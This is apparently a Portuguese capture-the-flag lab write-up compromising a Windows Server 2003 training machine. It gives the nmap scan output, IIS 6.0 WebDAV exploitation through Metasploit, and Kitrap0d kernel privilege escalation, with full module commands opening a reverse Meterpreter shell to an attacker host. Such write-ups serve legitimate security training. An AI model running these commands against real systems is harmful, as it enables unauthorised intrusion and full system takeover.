# Maq142 - Servidor Microsoft 32bits — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.142` (`cn-2k3`)
- **Data:** 18/02/2026 *(extraída do log do Metasploit)*

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap`:

```bash
nmap -sSV 192.168.10.142
```

```text
PORT     STATE SERVICE      VERSION
21/tcp   open  ftp          Microsoft ftpd
25/tcp   open  smtp         Microsoft ESMTP 6.0.3790.3959
53/tcp   open  domain       Simple DNS Plus
80/tcp   open  http         Microsoft IIS httpd 6.0
135/tcp  open  msrpc        Microsoft Windows RPC
139/tcp  open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds Microsoft Windows 2003 or 2008 microsoft-ds
1801/tcp open  msmq?
8099/tcp open  http         Microsoft IIS httpd 6.0
Service Info: Host: cn-2k3; OS: Windows Server 2003
```

*(Também estavam abertas as portas legadas `7`, `9`, `13`, `17`, `19`, `42` e RPC `1025–1040`, `2103–2107`.)*

## 2. Acesso Inicial (IIS WebDAV `ScStoragePathFromUrl`)

Inicialmente tentei exploits SMB (`EternalBlue` e `EternalRomance`) na porta `445`, sem sucesso na obtenção da shell.

Parti então para o serviço **WebDAV** do **IIS 6.0**, explorando a vulnerabilidade `windows/iis/iis_webdav_scstoragepathfromurl` (*buffer overflow* na função `ScStoragePathFromUrl` da biblioteca `httpext.dll` por meio de um cabeçalho `If` excessivamente longo em uma requisição `PROPFIND`).

A exploração retornou uma sessão Meterpreter como `NT AUTHORITY\NETWORK SERVICE`, já suficiente para capturar a flag:

- **Flag:** `<FLAG_REDACTED>`

## 3. Escalação de Privilégios (`Kitrap0d` — MS10-015)

Para praticar a escalação de privilégios, precisei sair da conta restrita `NT AUTHORITY\NETWORK SERVICE`.

Como o processo original do IIS (`w3wp.exe`) era instável e derrubava a máquina durante a exploração de memória, listei os processos com `ps` e migrei para o `davcdata.exe`, bem mais estável.

Em seguida, coloquei a sessão em *background* (`Ctrl+Z`) e executei o exploit de kernel **Kitrap0d (MS10-015)**, que explora uma vulnerabilidade no tratamento de aplicações 16 bits (VDM) em `ntoskrnl.exe`:

```text
use exploit/windows/local/ms10_015_kitrap0d
set SESSION 3
set LHOST 192.168.100.2
set LPORT 9999
run
```

```text
[*] Meterpreter session 4 opened (192.168.100.2:9999 -> 192.168.10.142:1092) at 2026-02-18 11:52:56 -0300
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

Privilégios elevados com sucesso para `NT AUTHORITY\SYSTEM`.
